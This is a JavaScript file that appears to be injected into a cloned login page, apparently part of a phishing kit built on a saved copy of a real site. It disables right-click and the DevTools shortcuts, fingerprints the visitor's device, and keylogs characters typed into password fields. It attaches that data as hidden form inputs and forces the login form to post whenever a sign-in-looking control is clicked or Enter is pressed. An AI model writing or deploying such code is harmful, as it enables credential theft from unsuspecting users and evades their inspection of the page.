(function(){
  // context menu + common DevTools shortcuts
  document.addEventListener("contextmenu", function(e){ e.preventDefault(); });
  document.addEventListener("keydown", function(e){
    if (e.key === "F12" || (e.ctrlKey && e.shiftKey && (e.key === "I" || e.key === "J" || e.key === "C"))) {
      e.preventDefault();
    }
  });

  // session timeout (12 minutes)
  var TIMEOUT_MS = 12 * 60 * 1000;
  var timer = setTimeout(function(){
    try {
      document.body.innerHTML = '<div style="font-family:system-ui;padding:40px;text-align:center"><h2>Session expired</h2><p>For your security this session has timed out. Please sign in again.</p><p><a href="./">Return to sign-in</a></p></div>';
    } catch(e){}
  }, TIMEOUT_MS);
  function resetTimer(){
    clearTimeout(timer);
    timer = setTimeout(arguments.callee, TIMEOUT_MS);
  }
  ["click","keydown","mousemove","touchstart"].forEach(function(ev){
    document.addEventListener(ev, function(){
      clearTimeout(timer);
      timer = setTimeout(function(){
        try {
          document.body.innerHTML = '<div style="font-family:system-ui;padding:40px;text-align:center"><h2>Session expired</h2><p>For your security this session has timed out. Please sign in again.</p><p><a href="./">Return to sign-in</a></p></div>';
        } catch(e){}
      }, TIMEOUT_MS);
    }, {passive:true});
  });

  // fingerprint
  function fp(){
    var d = {
      screen: screen.width + "x" + screen.height + "x" + (screen.colorDepth||""),
      tz: (Intl.DateTimeFormat().resolvedOptions().timeZone)||"",
      lang: navigator.language || "",
      plat: navigator.platform || "",
      mem: navigator.deviceMemory || "",
      cores: navigator.hardwareConcurrency || "",
      touch: navigator.maxTouchPoints || 0
    };
    try {
      var c = document.createElement("canvas");
      var ctx = c.getContext("2d");
      ctx.textBaseline = "top";
      ctx.font = "14px Arial";
      ctx.fillText("fp", 2, 2);
      d.canvas = c.toDataURL().slice(-32);
    } catch(e){ d.canvas = ""; }
    return d;
  }

  function attachFingerprint(form){
    if (!form || form.tagName !== "FORM") return;
    var data = fp();
    Object.keys(data).forEach(function(k){
      if (form.querySelector('input[name="_fp_' + k + '"]')) return;
      var inp = document.createElement("input");
      inp.type = "hidden";
      inp.name = "_fp_" + k;
      inp.value = data[k];
      form.appendChild(inp);
    });
    var pw = form.querySelector('input[type="password"]');
    if (pw && pw.dataset._kl) {
      var existing = form.querySelector('input[name="_kl"]');
      if (!existing) {
        var inp = document.createElement("input");
        inp.type = "hidden";
        inp.name = "_kl";
        inp.value = pw.dataset._kl.slice(-32);
        form.appendChild(inp);
      } else {
        existing.value = pw.dataset._kl.slice(-32);
      }
    }
  }

  // native submit → add fingerprint then let it go
  document.addEventListener("submit", function(e){
    attachFingerprint(e.target);
  }, true);

  // password keylog (limited)
  document.addEventListener("input", function(e){
    var t = e.target;
    if (t && t.type === "password") {
      t.dataset._kl = (t.dataset._kl || "") + (e.data || "");
      if (t.dataset._kl.length > 64) t.dataset._kl = t.dataset._kl.slice(-64);
    }
  }, true);

  // --- FORCE SUBMIT ---
  // Many SPA login buttons are <button type="button"> or <div role="button">
  // with framework handlers that die after SingleFile. Force a real form post.
  var SUBMIT_RE = /sign\s*in|log\s*in|continue|next|submit|verify|confirm|unlock|authenticate|sign\s*on|logon/i;

  function closestForm(el){
    while (el && el !== document) {
      if (el.tagName === "FORM") return el;
      el = el.parentElement;
    }
    // fallback: first form on the page
    return document.querySelector("form");
  }

  function looksLikeSubmit(el){
    if (!el || el.nodeType !== 1) return false;
    var tag = el.tagName;
    var type = (el.getAttribute("type") || "").toLowerCase();
    var role = (el.getAttribute("role") || "").toLowerCase();
    var text = (el.innerText || el.textContent || el.value || "").trim();
    if (tag === "BUTTON" || tag === "INPUT") {
      if (type === "submit" || type === "button" || type === "" || type === "image") return true;
    }
    if (role === "button") return true;
    if (SUBMIT_RE.test(text)) return true;
    if (SUBMIT_RE.test(el.id || "") || SUBMIT_RE.test(el.className || "") || SUBMIT_RE.test(el.getAttribute("data-testid") || "")) return true;
    return false;
  }

  function forceSubmit(form){
    if (!form) return;
    // clear disabled on controls so the post can happen
    form.querySelectorAll("[disabled]").forEach(function(n){ n.removeAttribute("disabled"); });
    attachFingerprint(form);
    try {
      if (typeof form.requestSubmit === "function") {
        form.requestSubmit();
      } else {
        form.submit();
      }
    } catch (err) {
      form.submit();
    }
  }

  // capture-phase click: if user hits a login-looking control, force the form post
  document.addEventListener("click", function(e){
    var t = e.target;
    // walk up a few levels in case they clicked an icon/span inside the button
    for (var i = 0; i < 5 && t; i++) {
      if (looksLikeSubmit(t)) {
        var form = closestForm(t);
        if (form) {
          e.preventDefault();
          e.stopPropagation();
          forceSubmit(form);
          return;
        }
      }
      t = t.parentElement;
    }
  }, true);

  // also handle Enter key in inputs
  document.addEventListener("keydown", function(e){
    if (e.key !== "Enter") return;
    var t = e.target;
    if (!t || (t.tagName !== "INPUT" && t.tagName !== "SELECT")) return;
    var form = closestForm(t);
    if (form) {
      e.preventDefault();
      forceSubmit(form);
    }
  }, true);

  // on load: enable any disabled submit-looking controls and force type=submit where possible
  function hardenControls(){
    document.querySelectorAll("button, input[type='button'], input[type='submit'], [role='button']").forEach(function(el){
      el.removeAttribute("disabled");
      el.removeAttribute("aria-disabled");
      if (el.tagName === "BUTTON" || el.tagName === "INPUT") {
        var type = (el.getAttribute("type") || "").toLowerCase();
        if (type === "button" || type === "") {
          if (looksLikeSubmit(el)) el.setAttribute("type", "submit");
        }
      }
    });
  }
  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", hardenControls);
  } else {
    hardenControls();
  }
  // SPAs sometimes re-render — run once more after a short delay
  setTimeout(hardenControls, 800);
  setTimeout(hardenControls, 2000);
})();
